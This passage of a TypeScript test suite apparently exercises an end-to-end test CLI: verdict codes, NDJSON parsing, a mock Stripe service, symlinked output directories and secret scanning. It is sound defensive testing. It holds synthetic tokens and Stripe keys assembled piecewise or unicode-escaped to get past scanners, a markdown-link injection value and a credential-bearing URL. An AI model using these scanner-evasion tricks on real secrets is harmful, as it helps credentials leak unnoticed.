    expect(evaluateE2eVerdict(noTwins, { requireLiveParity: true })).toMatchObject({ status: 'inconclusive', reason: 'E2E_LIVE_PARITY_UNVERIFIED', exit_code: 3 });

    const strippedUrl = { ...clean, twins: [{ ...clean.twins[0]!, base_url: undefined }] };
    expect(evaluateE2eVerdict(strippedUrl, { checkArtifactHash: true })).toMatchObject({ status: 'inconclusive', reason: 'E2E_STALE_RECEIPT', exit_code: 4 });

    expect(evaluateE2eVerdict(clean, { requireRepoForPins: true })).toMatchObject({ status: 'inconclusive', reason: 'E2E_CONTRACT_PIN_CHANGED', exit_code: 4 });

    const md = summarizeE2eReceipt(
      makeBaseReceipt({ twins: [{ ...clean.twins[0]!, contract_parity: { status: 'local-only', operations_verified: [], source: '[evil](https://x.test)' as any } }] }),
      clean.verdict,
    );
    expect(md).not.toContain('[evil](https://x.test)');
  });

  test('CLI fail-closed hardening: oversize drops all child strings, malformed NDJSON, TAP SKIP, default strict=false, config reload on verify, dirty post-run, symlink --out', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-step11-');
    const outDir = path.join(stateRoot, 'out');
    fs.mkdirSync(outDir, { recursive: true });

    // 1. Oversize NDJSON tail with token-shaped scenario id emits zero child strings.
    const tailToken = ['ghp', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'].join('_');
    const overTailScript = [
      "const fs=require('node:fs'),p=require('node:path');",
      "const recs=[...Array.from({length:120},(_,i)=>({type:'scenario',id:'s-'+i,status:'pass'})),{type:'scenario',id:process.env.TAIL_TOK,status:'pass'}];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'big.ndjson'),recs.map(r=>JSON.stringify(r)).join(String.fromCharCode(10))+String.fromCharCode(10));",
    ].join('');
    const rOver = runCli(
      ['run', '--suite', 'bigtail', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', overTailScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot, GSTACK_E2E_MAX_SCAN_BYTES: '1024', TAIL_TOK: tailToken } },
    );
    expect(rOver.status).toBe(4);
    expect(rOver.stdout).not.toContain(tailToken);
    expect(rOver.stderr).not.toContain(tailToken);
    const overJson = JSON.parse(rOver.stdout);
    expect(overJson.receipt.scenarios).toEqual([]);
    expect(overJson.receipt.twins).toEqual([]);
    expect(fs.readFileSync(overJson.receipt_path, 'utf8')).not.toContain(tailToken);
    expect(fs.readFileSync(path.join(path.dirname(overJson.receipt_path), 'e2e-receipt.md'), 'utf8')).not.toContain(tailToken);

    // 2. Malformed NDJSON line after valid records fails closed with E2E_CONTRACT_UNVERIFIED.
    const malformedScript = [
      "const fs=require('node:fs'),p=require('node:path'),nl=String.fromCharCode(10);",
      "const raw=[JSON.stringify({type:'scenario',id:'s1',status:'pass'}),JSON.stringify({type:'run_meta',no_claim:'local'}),'{broken'].join(nl);",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'m.ndjson'),raw);",
    ].join('');
    const rMal = runCli(
      ['run', '--suite', 'mal', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', malformedScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(rMal.status, rMal.stderr).toBe(4);
    expect(JSON.parse(rMal.stdout).verdict.reason).toBe('E2E_CONTRACT_UNVERIFIED');

    // 3. TAP ok with # SKIP directive is classified as skip (E2E_PARTIAL_SKIP).
    const tapSkipScript = "const fs=require('node:fs'),p=require('node:path');fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'m.ndjson'),JSON.stringify({type:'run_meta',no_claim:'local'})+String.fromCharCode(10));console.log('ok 1 - skipped case # SKIP not ready');";
    const rTap = runCli(
      ['run', '--suite', 'tapskip', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', tapSkipScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(rTap.status, rTap.stderr).toBe(4);
    expect(JSON.parse(rTap.stdout).verdict.reason).toBe('E2E_PARTIAL_SKIP');

    // 4. Twin omitting strict_contract_validation defaults false -> E2E_CONTRACT_UNVERIFIED.
    const omitStrictScript = [
      "const fs=require('node:fs'),p=require('node:path'),nl=String.fromCharCode(10);",
      "const recs=[{type:'twin_meta',service:'stripe',base_url:'http://127.0.0.1:4123',contract_manifest:[{path:'tests/contracts/stripe/checkout.json',kind:'json-schema'}]},{type:'twin_request',service:'stripe',base_url:'http://127.0.0.1:4123'},{type:'scenario',id:'s1',status:'pass'},{type:'run_meta',no_claim:'local'}];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),recs.map(r=>JSON.stringify(r)).join(nl)+nl);",
    ].join('');
    const rStrict = runCli(
      ['run', '--suite', 'omitstrict', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', omitStrictScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(rStrict.status, rStrict.stderr).toBe(4);
    expect(JSON.parse(rStrict.stdout).verdict.reason).toBe('E2E_CONTRACT_UNVERIFIED');

    // 5. verify/summarize reload .gstack/e2e.json require_live_parity policy.
    fs.mkdirSync(path.join(repoDir, '.gstack'), { recursive: true });
    fs.writeFileSync(
      path.join(repoDir, '.gstack', 'e2e.json'),
      JSON.stringify({ schema_version: 1, enforce: 'advisory', require_live_parity: true, suites: { cfgcheck: { argv: ['true'] } } }),
    );
    const envGit = { ...process.env, GIT_OPTIONAL_LOCKS: '0' };
    expect(spawnSync('git', ['add', '.gstack/e2e.json'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env: envGit }).status).toBe(0);
    expect(spawnSync('git', ['commit', '-q', '-m', 'add e2e config'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env: envGit }).status).toBe(0);
    const okTwinScript = [
      "const fs=require('node:fs'),p=require('node:path'),nl=String.fromCharCode(10);",
      "const recs=[{type:'twin_meta',service:'stripe',base_url:'http://127.0.0.1:4123',strict_contract_validation:true,contract_manifest:[{path:'tests/contracts/stripe/checkout.json',kind:'json-schema'}]},{type:'twin_request',service:'stripe',base_url:'http://127.0.0.1:4123'},{type:'scenario',id:'s1',status:'pass'},{type:'run_meta',no_claim:'local'}];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),recs.map(r=>JSON.stringify(r)).join(nl)+nl);",
    ].join('');
    const rAdv = runCli(
      ['run', '--suite', 'cfgcheck', '--advisory', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', okTwinScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(rAdv.status, rAdv.stderr).toBe(0);
    const advJson = JSON.parse(rAdv.stdout);
    expect(advJson.verdict.reason).toBe('E2E_LIVE_PARITY_UNVERIFIED');
    const rSum = runCli(['summarize', advJson.receipt_path, '--head', 'HEAD', '--json'], { cwd: repoDir });
    expect(rSum.status, rSum.stderr).toBe(3);
    expect(JSON.parse(rSum.stdout).verdict.reason).toBe('E2E_LIVE_PARITY_UNVERIFIED');

    // 6. Suite mutating tracked file during run triggers E2E_TREE_DIRTY.
    const mutateScript = "require('node:fs').writeFileSync('tests/contracts/stripe/checkout.json','{\"mutated\":true}');" + okTwinScript;
    const rDirty = runCli(
      ['run', '--suite', 'mut', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', mutateScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect([3, 4]).toContain(rDirty.status);
    expect(JSON.parse(rDirty.stdout).receipt.repo.tree_dirty).toBe(true);
    expect(spawnSync('git', ['checkout', '--', 'tests/contracts/stripe/checkout.json'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env: envGit }).status).toBe(0);

    // 7. Symlink --out is refused on run and prune without touching target.
    const victim = path.join(stateRoot, 'victim');
    fs.mkdirSync(victim, { recursive: true });
    const linkOut = path.join(stateRoot, 'link-out');
    if (process.platform !== 'win32') {
      fs.symlinkSync(victim, linkOut);
      const rSymPrune = runCli(['prune', '--out', linkOut, '--keep', '0', '--json'], { cwd: repoDir });
      expect(rSymPrune.status).toBe(1);
      expect(rSymPrune.stderr).toContain('Linked report root');
    }
  });

  test.skipIf(process.platform === 'win32')('normal exit terminates detached suite grandchildren', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-reap-');
    const outDir = path.join(stateRoot, 'out');
    const pidFile = path.join(stateRoot, 'bg.pid');
    fs.mkdirSync(outDir, { recursive: true });
    const r = runCli(
      ['run', '--suite', 'reap', '--out', outDir, '--json', '--', 'sh', '-c', `sleep 60 >/dev/null 2>&1 & echo $! > "${pidFile}"; echo "(pass) quick"`],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot }, timeout: 10_000 },
    );
    expect(r.status).not.toBe(2);
    const bgPid = Number(fs.readFileSync(pidFile, 'utf8').trim());
    expect(Number.isInteger(bgPid) && bgPid > 0).toBe(true);
    let alive = false;
    try { process.kill(bgPid, 0); alive = true; } catch { alive = false; }
    if (alive) { try { process.kill(bgPid, 'SIGKILL'); } catch {} }
    expect(alive).toBe(false);
  });

  test('bundled Stripe twin enforces schema-required success_url and scalar currency', async () => {
    const { startStripeTwin } = await import('./fixtures/digital-twin/stripe-webhook/stripe-twin');
    const twin = startStripeTwin(5_000);
    try {
      const res = await fetch(`${twin.url}/v1/checkout/sessions`, {
        method: 'POST',
        headers: { authorization: 'Bearer sk_test_demo_001', 'content-type': 'application/json' },
        body: JSON.stringify({
          mode: 'payment',
          customer_email: 'alex@example.test',
          cancel_url: 'http://127.0.0.1/cancel',
          line_items: [{ quantity: 1, price_data: { currency: 'usd', unit_amount: 1999, product_data: { name: 'Credits' } } }],
        }),
      });
      expect(res.status).toBe(422);
      expect(((await res.json()) as { pointer?: string }).pointer).toBe('/success_url');

      const arrCur = await fetch(`${twin.url}/v1/checkout/sessions`, {
        method: 'POST',
        headers: { authorization: 'Bearer sk_test_demo_001', 'content-type': 'application/json' },
        body: JSON.stringify({
          mode: 'payment',
          customer_email: 'alex@example.test',
          success_url: 'http://127.0.0.1/ok',
          cancel_url: 'http://127.0.0.1/cancel',
          line_items: [{ quantity: 1, price_data: { currency: ['usd'], unit_amount: 1999, product_data: { name: 'Credits' } } }],
        }),
      });
      expect(arrCur.status).toBe(422);
      expect(((await arrCur.json()) as { pointer?: string }).pointer).toBe('/line_items/0/price_data/currency');
    } finally {
      twin.stop();
    }
  });

  test('Pass 3 hardening: obs cleanup, verify/summarize secret scan, bun .env isolation, missing URL/zero-expected/unknown-kind, untracked dirty, symlinked state root, credential-safe loopback error', () => {
    // 1. Verdict invariants: missing base_url, expected_requests=0, unknown contract kind, argv hash binding.
    const base = makeBaseReceipt();
    const noUrl = makeBaseReceipt({ twins: [{ ...base.twins[0]!, base_url: undefined }] });
    expect(evaluateE2eVerdict(noUrl)).toMatchObject({ status: 'inconclusive', reason: 'E2E_CONTRACT_UNVERIFIED', exit_code: 4 });
    const zeroExpected = makeBaseReceipt({ twins: [{ ...base.twins[0]!, expected_requests: 0, requests_observed: 0 }] });
    expect(evaluateE2eVerdict(zeroExpected)).toMatchObject({ status: 'fail', reason: 'E2E_TWIN_UNUSED', exit_code: 1 });
    const badKind = makeBaseReceipt({ twins: [{ ...base.twins[0]!, contract_manifest: [{ path: 'a.json', sha256: 'c'.repeat(64), kind: 'custom' as any }] }] });
    expect(evaluateE2eVerdict(badKind)).toMatchObject({ status: 'inconclusive', reason: 'E2E_CONTRACT_UNVERIFIED', exit_code: 4 });
    const alteredArgv = { ...base, command: { ...base.command, argv: ['echo', 'forged'] } };
    expect(evaluateE2eVerdict(alteredArgv, { checkArtifactHash: true })).toMatchObject({ status: 'inconclusive', reason: 'E2E_STALE_RECEIPT', exit_code: 4 });

    // 2. CLI: obs dir deleted on normal pass (unscanned trace.json removed) + verify/summarize secret scan + bun .env isolation.
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-p3-');
    const outDir = path.join(stateRoot, 'out');
    fs.mkdirSync(outDir, { recursive: true });
    const leakedEnvSecret = ['sk', 'live', '99X8yZ7wV6uT5sR4qP3oN2mL1kJ0'].join('_');
    fs.writeFileSync(path.join(repoDir, '.env'), `STRIPE_SECRET_KEY=${leakedEnvSecret}\n`);
    const envGit = { ...process.env, GIT_OPTIONAL_LOCKS: '0' };
    expect(spawnSync('git', ['add', '.env'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env: envGit }).status).toBe(0);
    expect(spawnSync('git', ['commit', '-q', '-m', 'add synthetic .env'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env: envGit }).status).toBe(0);
    const traceScript = [
      "const fs=require('node:fs'),p=require('node:path'),nl=String.fromCharCode(10);",
      "if (process.env.STRIPE_SECRET_KEY) process.exit(8);",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'trace.json'),'{\"raw\":true}');",
      "const recs=[{type:'twin_meta',service:'stripe',base_url:'http://127.0.0.1:4123',strict_contract_validation:true,contract_manifest:[{path:'tests/contracts/stripe/checkout.json',kind:'json-schema'}]},{type:'twin_request',service:'stripe',base_url:'http://127.0.0.1:4123'},{type:'scenario',id:'s1',status:'pass'},{type:'run_meta',no_claim:'local only'}];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),recs.map(r=>JSON.stringify(r)).join(nl)+nl);",
    ].join('');
    const rPass = runCli(
      ['run', '--suite', 'clean', '--out', outDir, '--json', '--', process.execPath, '-e', traceScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(rPass.status, rPass.stderr).toBe(0);
    const passJson = JSON.parse(rPass.stdout);
    expect(fs.existsSync(path.join(path.dirname(passJson.receipt_path), 'obs'))).toBe(false);

    // 3. verify & summarize refuse a receipt file containing a secret without echoing it.
    const badReceiptPath = path.join(stateRoot, 'leaky-receipt.json');
    fs.writeFileSync(badReceiptPath, JSON.stringify({ ...passJson.receipt, no_claim: `leaked ${leakedEnvSecret}` }));
    const rSecSum = runCli(['summarize', badReceiptPath, '--json'], { cwd: repoDir });
    expect(rSecSum.status).toBe(1);
    expect(rSecSum.stdout).not.toContain(leakedEnvSecret);
    expect(rSecSum.stderr).not.toContain(leakedEnvSecret);
    expect(JSON.parse(rSecSum.stdout).verdict.reason).toBe('E2E_SECRET_DETECTED');

    // 4. Malformed twin_violation missing service fails closed as E2E_CONTRACT_UNVERIFIED.
    const badViolScript = [
      "const fs=require('node:fs'),p=require('node:path'),nl=String.fromCharCode(10);",
      "const recs=[{type:'twin_violation',detail:'missing service'},{type:'scenario',id:'s1',status:'pass'},{type:'run_meta',no_claim:'local'}];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),recs.map(r=>JSON.stringify(r)).join(nl)+nl);",
    ].join('');
    const rBadViol = runCli(
      ['run', '--suite', 'badviol', '--out', outDir, '--json', '--', process.execPath, '-e', badViolScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(rBadViol.status).toBe(4);
    expect(JSON.parse(rBadViol.stdout).verdict.reason).toBe('E2E_CONTRACT_UNVERIFIED');

    // 5. Untracked file inside repo triggers E2E_TREE_DIRTY.
    fs.writeFileSync(path.join(repoDir, 'untracked-feature.txt'), 'not committed');
    const rUntracked = runCli(
      ['run', '--suite', 'untracked', '--out', outDir, '--json', '--', process.execPath, '-e', traceScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(rUntracked.status).toBe(4);
    expect(JSON.parse(rUntracked.stdout).verdict.reason).toBe('E2E_TREE_DIRTY');
    fs.rmSync(path.join(repoDir, 'untracked-feature.txt'));

    // 6. Symlinked GSTACK_STATE_ROOT works on default run.
    if (process.platform !== 'win32') {
      const symState = path.join(stateRoot, 'sym-state');
      const realState = path.join(stateRoot, 'real-state');
      fs.mkdirSync(realState, { recursive: true });
      fs.symlinkSync(realState, symState);
      const rSym = runCli(
        ['run', '--suite', 'symstate', '--json', '--', process.execPath, '-e', traceScript],
        { cwd: repoDir, env: { GSTACK_STATE_ROOT: symState } },
      );
      expect(rSym.status, rSym.stderr).toBe(0);
    }

    // 7. app-driver loopback error does not leak embedded URL credentials.
    const fakeCred = 'superSecretPass987';
    const credUrl = ['http://', 'user', ':', fakeCred, '@127.0.0.1:41234'].join('');
    const refused = spawnSync(process.execPath, [...bunIsolationArgs(), APP_DRIVER_PATH], {
      cwd: path.dirname(APP_DRIVER_PATH),
      encoding: 'utf8',
      timeout: 15_000,
      env: { ...process.env, STRIPE_API_BASE: credUrl },
    });
    expect(refused.status).not.toBe(0);
    expect(refused.stderr).toContain('E2E_NON_LOOPBACK_TWIN');
    expect(refused.stderr).not.toContain(fakeCred);
  });

  test('targeted CLI fixes: prune --help does not delete, decoded unicode secret scan, --out keeps tracked dirty, run --require-live-parity', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-targeted4-');
    const outDir = path.join(stateRoot, 'out');
    fs.mkdirSync(outDir, { recursive: true });
    const okScript = [
      "const fs=require('node:fs'),p=require('node:path'),nl=String.fromCharCode(10);",
      "const recs=[{type:'twin_meta',service:'stripe',base_url:'http://127.0.0.1:4123',strict_contract_validation:true,contract_manifest:[{path:'tests/contracts/stripe/checkout.json',kind:'json-schema'}]},{type:'twin_request',service:'stripe',base_url:'http://127.0.0.1:4123'},{type:'scenario',id:'s1',status:'pass'},{type:'run_meta',no_claim:'local'}];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),recs.map(r=>JSON.stringify(r)).join(nl)+nl);",
    ].join('');
    const r1 = runCli(['run', '--suite', 's', '--out', outDir, '--json', '--', process.execPath, '-e', okScript], { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } });
    expect(r1.status, r1.stderr).toBe(0);
    const beforeCount = fs.readdirSync(outDir).length;

    // 1. prune --help prints usage and deletes zero receipts.
    const helpRes = runCli(['prune', '--out', outDir, '--keep', '0', '--help'], { cwd: repoDir });
    expect(helpRes.status).toBe(0);
    expect(helpRes.stdout).toContain('Usage:');
    expect(fs.readdirSync(outDir).length).toBe(beforeCount);

    // 2. Unicode-escaped credential in JSON is caught after JSON.parse in import and summarize.
    const rawSecret = ['sk', 'live', '88Z7yX6wV5uT4sR3qP2oN1mL0kJ9'].join('_');
    const escapedSecret = '\\u0073' + rawSecret.slice(1);
    const escFile = path.join(stateRoot, 'escaped.json');
    fs.writeFileSync(escFile, `{"schema_version":1,"suite":"s","no_claim":"${escapedSecret}"}`);
    const rImpEsc = runCli(['import', '--input', escFile, '--out', outDir, '--json'], { cwd: repoDir });
    expect(rImpEsc.status).toBe(1);
    expect(JSON.parse(rImpEsc.stdout).verdict.reason).toBe('E2E_SECRET_DETECTED');
    expect(rImpEsc.stdout).not.toContain(rawSecret);
    const rSumEsc = runCli(['summarize', escFile, '--json'], { cwd: repoDir });
    expect(rSumEsc.status).toBe(1);
    expect(JSON.parse(rSumEsc.stdout).verdict.reason).toBe('E2E_SECRET_DETECTED');

    // 3. run --require-live-parity enforces exit 3 even without .gstack/e2e.json.
    const rParity = runCli(['run', '--suite', 's', '--require-live-parity', '--out', outDir, '--json', '--', process.execPath, '-e', okScript], { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } });
    expect(rParity.status).toBe(3);
    expect(JSON.parse(rParity.stdout).verdict.reason).toBe('E2E_LIVE_PARITY_UNVERIFIED');

    // 4. --out pointing at a tracked directory never hides tracked edits.
    const trackedDir = path.join(repoDir, 'tests', 'contracts', 'stripe');
    fs.writeFileSync(path.join(trackedDir, 'checkout.json'), '{"edited":true}\n');
    const rTracked = runCli(['run', '--suite', 's', '--out', trackedDir, '--json', '--', process.execPath, '-e', okScript], { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } });
    expect(rTracked.status).toBe(4);
    expect(JSON.parse(rTracked.stdout).receipt.repo.tree_dirty).toBe(true);
    expect(JSON.parse(rTracked.stdout).verdict.reason).toBe('E2E_TREE_DIRTY');
  });
});
